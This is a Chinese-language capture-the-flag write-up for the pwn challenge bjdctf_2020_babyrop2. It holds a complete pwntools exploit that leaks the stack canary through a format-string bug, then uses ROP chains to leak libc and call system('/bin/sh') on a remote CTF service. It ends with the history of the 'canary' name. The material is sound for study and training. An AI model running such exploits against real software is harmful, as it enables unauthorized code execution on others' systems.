---
title: pwn解题-bjdctf_2020_babyrop2
date: 2026-12-09 03:58:52
description: 64 位、开启了 Canary 的栈溢出题。gift 里藏了个格式化字符串漏洞，用 %7$p 把 TLS 里的 Canary 泄露出来；vuln 的 read 可以溢出，填回 Canary 原值绕过保护后，先 puts 泄露 libc、LibcSearcher 定出基址，再用第二条 ROP 链 ret2libc 执行 system("/bin/sh") 拿 shell。
categories: CTF
tags:
  - pwn
  - stack-overflow
  - 格式化字符串
  - ret2libc
---

文件

```text
chall: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=518d36dd3e48e8f41e6af42366a82e5e8592cdcd, not stripped
```

checksec

```text
RELRO          Stack Canary  CFI      NX          PIE           RPATH     RUNPATH     Symbols     SafeStack           Stack Clash  W^X Seg  Selfrando     Sanitizers  FORTIFY Lvl  GLIBCXX Assert  FORTIFY  Fortified  Fortifiable  Name
Partial RELRO  Canary Found  Unknown  NX enabled  PIE Disabled  No RPATH  No RUNPATH  77 symbols  No SafeStack Found  No Probes    Enabled  No Selfrando  None        Unknown      Unknown         No       0          1            chall
```

main函数

![main 函数反编译](/images/posts/bjdctf_2020_babyrop2/image-2.png)

```c
lVar1 = *(long *)(in_FS_OFFSET + 0x28);
。。。。。。
if (lVar1 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
}
```

构成了一个栈溢出的金丝雀保护（canary）

init(param_1);

![init 函数反编译](/images/posts/bjdctf_2020_babyrop2/image-3.png)

主要负责题目的初始化

gift()

![gift 函数反编译](/images/posts/bjdctf_2020_babyrop2/image-4.png)

可以看到 `printf(local_18);` 一个格式化字符串的漏洞

vuln()

![vuln 函数反编译](/images/posts/bjdctf_2020_babyrop2/image-5.png)

危险函数 `read`，栈溢出，劫持 rip

直观看一下加上canary的栈空间是怎么样的

```text
低地址
+------------------+
| buf              |
+------------------+
| Canary           | ← 用于检测溢出
+------------------+
| saved rbp        |
+------------------+
| 返回地址          |
+------------------+
高地址
```

如果我们填入payload，那么canary就会被改变，无法通过canary保护，所以我们要做的就是既覆盖了返回地址，又不改变canary的值，但写栈方式是从低地址向高地址连续写---只能用canary原来的值去覆盖canary那块内存空间

现在问题就在于我们怎么知道canary的初值是多少

利用格式化字符串，让printf带我们去把栈上的值取回来

`printf(%N$p)`

N具体为多少，AI的建议是自己去试

输出后得结果是

![%N$p 泄露栈上数据，%7$p 即为 canary](/images/posts/bjdctf_2020_babyrop2/image-6.png)

Q1:gift 和 vuln 是两个不同函数，栈地址也不一样，为什么 Canary 相同

A1:

因为 Canary 的值保存在当前线程的 TLS 中：fs:0x28

每个函数进入时，都是把同一个原始值复制到自己的栈帧：

```c
void gift()
{
    stack_canary = fs:0x28;
}

void vuln()
{
    stack_canary = fs:0x28;
}
```

所以：

```text
gift 栈上的 Canary
        =
vuln 栈上的 Canary
        =
当前线程 fs:0x28 中的 Canary
```

变化的是保存 Canary 的栈地址，不变的是Canary 的数值。

解题思路：泄露canary + ret2libc + ROP

分步写exploit.py

```python
from pwn import *
from LibcSearcher import LibcSearcher

#全局环境初始化配置
context.log_level = 'info'
elf = context.binary = ELF('./chall', checksec=False)

p = remote("64cd6a2ffd886e1638baa3e2.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="64cd6a2ffd886e1638baa3e2.tcp-ctf2.dasctf.com")
```

第一步负责泄露canary

```python
def leak_canary(p):
    p.sendlineafter(b"gift to help u!", b"%7$p")

    p.recvuntil(b"0x")   #定位起点，丢弃0x前面所有的无用提示文字
    canary = int(p.recvuntil(b"Pull up", drop=True), 16)  #截取终点，剥离后缀，并将这段字节串按 16 进制解析为 Python 整数

    # 消费 vuln 的提示，接下来可以直接发送 payload
    p.recvuntil(b"story!\n") #持续读取目标程序输出的数据流，直到完整接收到 story!\n（包含末尾的换行符 \n）为止才继续执行下一行代码。

    return canary
```

调用

```python
canary = leak_canary(p)
log.success(f"canary = {canary:#x}")
```

确保交互正常、格式化字符串编号正确、Canary 解析正确

第二步验证栈溢出结构

```python
def build_payload(canary, chain):
    payload = flat(
        b"A" * 24,       # buf
        p64(canary),     # 恢复 Canary
        b"B" * 8,        # saved rbp
        *chain,          # ROP 链    
    )

    assert len(payload) <= 100
    return payload
```

若chain = [RET, POP_RDI, 0x601018]

```python
flat(..., *chain)  =  flat(..., RET, POP_RDI, 0x601018)
```

第三步构造泄露 libc 的 ROP + 计算libc地址 +getshell

```python
POP_RDI = 0x400993
RET = 0x4005f9

stage1 = build_payload(canary, [
    RET,
    POP_RDI,
    elf.got["puts"],
    elf.plt["puts"],

    RET,
    elf.sym["main"],
])

p.send(stage1)

puts_addrss = u64(p.recvline().strip().ljust(8, b'\x00'))


#根据泄露的 puts 地址查询 libc 数据库
libc = LibcSearcher("puts", puts_addrss)

#获取各符号在 libc 文件中的偏移
puts_offset = libc.dump("puts")
system_offset = libc.dump("system")
binsh_offset = libc.dump("str_bin_sh")
exit_offset = libc.dump("exit")

#根据 puts 的实际地址反推 libc 基址
libc_base = puts_addrss - puts_offset

#计算本次运行中的实际地址
system_addr = libc_base + system_offset
binsh_addr = libc_base + binsh_offset
exit_addr = libc_base + exit_offset

#第二次输入
canary2 = leak_canary(p)   
log.success(f"second canary = {canary2:#x}")

assert canary2 == canary

stage2 = build_payload(canary, [
    RET,
    POP_RDI,
    binsh_addr,
    system_addr,

    RET,
    exit_addr,
])

p.send(stage2.ljust(100, b"\0"))

p.interactive()
```

题外话：

这个名字源于 19 世纪末至 20 世纪初煤矿开采中的经典做法——“煤矿里的金丝雀”（Canary in a coal mine）。

**1. 历史典故**

在早期的煤矿井下，矿工们缺乏检测有毒气体的精密仪器。一氧化碳、甲烷等无色无味的毒气一旦泄漏，矿工往往在毫无察觉的情况下就会中毒窒息。为了保命，矿工们下井时会随身携带一只关在笼子里的金丝雀：极度敏感：金丝雀的新陈代谢极快，呼吸系统对一氧化碳等有毒气体比人类敏感得多。牺牲预警：只要井下出现微量毒气，金丝雀就会很快表现出烦躁、晕倒甚至死亡。矿工只要看到金丝雀倒下，就知道危险已经来临，必须立刻撤离矿井。

**2. 在计算机安全中的类比**

1997 年，安全研究人员在开发著名的 StackGuard（现代 GCC 栈保护机制的鼻祖）时，借用了这个典故，将放置在栈上的那个随机数命名为 Stack Canary：

| 维度 | 煤矿里的金丝雀 | 栈帧里的 Canary |
| --- | --- | --- |
| 威胁来源 | 泄漏的有毒气体 | 缓冲区溢出写入的恶意数据 |
| 核心保护对象 | 矿工的生命 | 函数的返回地址（Return Address） |
| 哨兵位置 | 矿工身旁的鸟笼里 | 局部变量缓冲区与返回地址之间 |
| 预警机制 | 毒气先毒死金丝雀，矿工见状逃生 | 溢出数据先覆盖 Canary，程序检测到数值被改后立刻终止（__stack_chk_fail），阻止控制流被劫持 |

简单来说，它就是一个“牺牲自己、提前报警”的哨兵值：攻击者想要越过缓冲区去篡改后方的关键控制数据，就必然会先“踩死”这只挡在路中间的金丝雀，从而触发系统的警报机制。

知识点：

题目给了远程使用的 libc 文件：使用 `ELF("./libc.so.6")`，最准确。

没有给 libc，只泄露出了函数地址：使用 LibcSearcher 查询可能的 libc，但可能有多个候选。

如果给了一个libc.so.6

就将代码中的这一段：

```python
libc = LibcSearcher("puts", puts_addrss)

puts_offset = libc.dump("puts")
system_offset = libc.dump("system")
binsh_offset = libc.dump("str_bin_sh")
exit_offset = libc.dump("exit")

libc_base = puts_addrss - puts_offset

system_addr = libc_base + system_offset
binsh_addr = libc_base + binsh_offset
exit_addr = libc_base + exit_offset
```

替换为：

```python
libc = ELF("./libc.so.6", checksec=False)

libc_base = puts_addrss - libc.sym["puts"]

system_addr = libc_base + libc.sym["system"]
binsh_addr = libc_base + next(libc.search(b"/bin/sh\x00"))
exit_addr = libc_base + libc.sym["exit"]
```

没有 libc 文件，使用 LibcSearcher
